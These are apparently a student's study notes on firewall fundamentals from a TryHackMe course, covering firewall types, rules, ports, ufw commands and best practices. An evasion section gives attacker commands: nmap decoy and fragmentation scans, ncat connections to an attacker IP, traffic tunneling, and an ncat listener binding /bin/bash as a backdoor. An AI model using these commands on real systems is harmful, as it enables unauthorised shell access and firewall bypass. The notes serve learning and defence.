# Firewall Fundamentals — THM Cyber Security 101

A **firewall** is a security system — hardware, software, or both — that monitors and controls incoming and outgoing network traffic based on predetermined security rules. It acts as a **barrier between a trusted internal network and an untrusted external network** (like the internet).

> **Analogy:** A firewall is like a security guard at the entrance — it checks everyone against a list of allowed people and decides who gets in and who doesn't.

> **First line of defence** in cybersecurity — protects against unauthorised access, malware, and data breaches.

---

## Types of Firewalls

### By Location/Deployment

| Type | How It Works | Example |
|------|-------------|---------|
| **Network-based** | Hardware device sits between networks | Router firewall in a company |
| **Host-based** | Software running on an individual device | Windows Defender Firewall |
| **Cloud-based** | Managed online firewall service | AWS Security Groups |

> **Memory tip:** Network = protects the whole network. Host = protects one device. Cloud = protects cloud resources.

### By Inspection Method (Progression: Basic → Advanced)

| Firewall Type | Characteristics | Analogy |
|--------------|----------------|---------|
| **Stateless / Packet-Filtering** | Examines each packet in isolation; filters on IP, port, protocol; no memory of previous connections; efficient for high-speed networks | Treats every visitor as a stranger |
| **Stateful Inspection** | Tracks active connections and session state; recognises traffic patterns; complex rules applicable; monitors network connections | Recognises returning visitors |
| **Proxy Firewall** | Inspects data *inside* packets; provides content filtering and application control; decrypts and inspects SSL/TLS data packets | Reads your mail before passing it on |
| **Next-Generation Firewall (NGFW)** | All stateful features + deep packet inspection, intrusion prevention system (IPS), heuristic anomaly detection, SSL/TLS decryption | Advanced threat scanner at the gate |

> **Memory tip — Progression:** Packet-Filtering → Stateful → Proxy → NGFW (each adds a layer of intelligence)

---

## Firewall Rules

Rules determine what traffic is allowed or blocked, based on:
- **IP addresses** (source and destination)
- **Ports** (e.g., port 80 for HTTP)
- **Protocols** (TCP, UDP)
- **Applications**
- **Direction** — Inbound (coming in) or Outbound (going out)

**Example rules:**

| Rule | Action | Purpose |
|------|--------|---------|
| Allow port 80 (HTTP) | Permit | Incoming web traffic |
| Allow port 443 (HTTPS) | Permit | Secure web traffic |
| Block port 23 (Telnet) | Deny | Prevent unsafe remote access |
| Deny port 22/tcp (SSH) | Deny | Block SSH access |

> **Golden rule:** Always set a **default deny** policy — block everything unless explicitly allowed. This is the "least privilege" principle applied to network traffic.

---

## Common Ports to Know

| Port | Protocol | Use |
|------|---------|-----|
| **80** | HTTP | Web traffic |
| **443** | HTTPS | Secure web traffic |
| **22** | SSH | Remote login (Linux) |
| **3389** | RDP | Remote Desktop (Windows) |
| **21** | FTP | File transfer |
| **23** | Telnet | Legacy remote access (insecure) |
| **25** | SMTP | Email sending |

---

## How Firewalls Work — Step by Step

1. Traffic approaches the firewall
2. Firewall checks traffic against its ruleset
3. Matches an **Allow** rule → traffic passes through
4. Matches a **Deny/Block** rule → traffic is dropped
5. No rule matches → **default policy** applies:
   - **Default Deny** (secure) — block unless explicitly allowed
   - **Default Allow** (insecure) — allow unless explicitly blocked

---

## Linux Firewall Tools

Linux uses the **Netfilter** framework, with several utilities built on top:

| Tool | Description |
|------|-------------|
| **iptables** | Traditional, powerful command-line utility for firewall rules |
| **nftables** | Modern replacement for iptables with simplified syntax |
| **ufw** | Uncomplicated Firewall — user-friendly interface over iptables |
| **firewalld** | Dynamic firewall manager with support for zones and services |

---

## ufw Commands (Linux — Most Common in THM)

```bash
# Check firewall status
sudo ufw status

# Check status with numbered rules listed
sudo ufw status numbered

# Enable the firewall
sudo ufw enable

# Disable the firewall
sudo ufw disable

# Allow incoming traffic on a port
sudo ufw allow 22

# Allow specific port and protocol
sudo ufw allow 22/tcp

# Deny incoming traffic on a port
sudo ufw deny 80
sudo ufw deny 22/tcp

# Set default policies (recommended secure setup)
sudo ufw default deny incoming
sudo ufw default allow outgoing

# Delete a rule by number
sudo ufw delete 2
```

**Example output after `sudo ufw status numbered`:**
```
To          Action      From
--          ------      ----
[1] 22/tcp  DENY IN     Anywhere
[2] 22/tcp  DENY IN     Anywhere (v6)
```

---

## Windows Firewall

**Windows Defender Firewall with Advanced Security** is Windows' built-in firewall.

- **Inbound Rules** — control incoming traffic
- **Outbound Rules** — control outgoing traffic
- Managed via the Windows Defender Firewall console (GUI) or `netsh`/PowerShell commands

---

## Firewall Evasion Techniques (Attacker Perspective)

Understanding these helps defenders configure firewalls more robustly.

### 1. Source Spoofing / Decoy Scanning
Obscure the true source of a scan using decoy IP addresses:
```bash
nmap -sS -Pn -D RND,10.10.55.33,ME,RND -F <TARGET_IP>
```
`-D` specifies decoys; `ME` inserts the attacker's real IP among them.

### 2. Packet Fragmentation / MTU Manipulation
Break packets into small fragments that may bypass packet inspection:
```bash
# Fragment packets
nmap -f <TARGET_IP>

# Set specific MTU size
nmap --mtu 36 <TARGET_IP>
```

### 3. Port Hopping
Probe multiple ports to find one that is open through the firewall:
```bash
# On attacker machine — listen on multiple ports
for port in 21 23 25 26 27; do
  ncat -lvnp $port
done

# On target — attempt connection
ncat <ATTACKER_IP> <PORT>
```

### 4. Port Tunneling
Forward traffic through an allowed port to bypass restrictions:
```bash
# Tunnel target port 80 through open port 8008
ncat -lvnp 8008 -c "ncat <TARGET_SERVER> 80"

# Access the tunnelled service
http://<TARGET_SERVER>:8008
```

### 5. Backdoor via Non-Standard Port
Set up a shell listener on an unusual port that the firewall may not block:
```bash
# Attacker sets up listener with shell
ncat -lvnp 8081 -e /bin/bash

# Connect to the backdoor
ncat -vv <TARGET_IP> 8081
```

> **Evasion memory tip:**
> - Decoys → anonymity
> - Fragmentation → bypass packet inspection
> - Port hopping → find open doors
> - Tunneling → smuggle traffic through allowed ports

---

## Common Firewall Attacks & Misconfigurations

- **Port Scanning** — attacker probes ports to find what's open (`nmap`)
- **Tunneling attacks** — hiding malicious traffic inside allowed protocols (e.g., port 443)
- **Misconfigurations** — leaving unnecessary ports open, wrong rules, default credentials on the firewall device itself

---

## Best Practices

- **Default Deny** — block all traffic unless explicitly allowed
- **Least Privilege** — only open ports and services you genuinely need
- **Regularly audit and update rules** — remove stale or unnecessary rules
- **Use stateful firewalls** when possible — smarter than stateless
- **Combine with other tools** — IDS/IPS, VPNs, EDR; a firewall alone is not enough
- **Monitor firewall logs** — actively review to spot suspicious patterns

---

## Quick Summary Cheat Sheet

| Concept | Key Points |
|---------|-----------|
| **What** | Barrier controlling network traffic based on rules |
| **Types by location** | Network, Host, Cloud |
| **Types by method** | Stateless → Stateful → Proxy → NGFW (increasing intelligence) |
| **Rules based on** | IP, Port, Protocol, Direction (inbound/outbound) |
| **Stateful vs Stateless** | Stateful tracks sessions; Stateless checks each packet alone |
| **Linux tools** | ufw, iptables, nftables, firewalld |
| **Key ufw commands** | `status`, `enable`, `disable`, `allow`, `deny`, `default`, `delete` |
| **Evasion techniques** | Decoys, Fragmentation, Port Hopping, Tunneling, Non-standard ports |
| **Best practices** | Default Deny, Least Privilege, Audit regularly, Layer with other tools |

---
_@kayShahbaaz_